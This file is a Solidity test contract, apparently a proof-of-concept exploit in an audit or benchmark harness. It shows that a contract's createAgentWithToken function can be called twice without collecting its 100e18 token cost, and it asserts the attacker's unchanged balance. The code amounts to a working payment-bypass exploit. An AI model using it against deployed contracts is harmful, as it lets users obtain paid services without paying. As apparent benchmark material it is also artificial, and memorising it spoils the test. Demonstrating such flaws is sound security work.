// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_207_L11_r3 is ExhibitHarness {
    address private attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        _setupPayment();
        _fundAndTopUp();
        _createAgents();

        // Harmful outcome: the two createAgentWithToken calls did NOT pull the
        // 100e18 cost each. Balance should have dropped to 100e18 if payment
        // were actually collected; instead it stays at 300e18.
        assertEq(
            mockToken.balanceOf(attacker),
            300e18,
            "cost was actually pulled from the user"
        );
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndTopUp() private {
        mockToken.mint(attacker, 500e18);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 200e18);
        vm.stopPrank();
    }

    function _createAgents() private {
        vm.startPrank(attacker);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)),
            "proposal",
            address(0),
            "url",
            address(mockToken)
        );
        blueprint.createAgentWithToken(
            bytes32(uint256(2)),
            "proposal",
            address(0),
            "url",
            address(mockToken)
        );
        vm.stopPrank();
    }
}
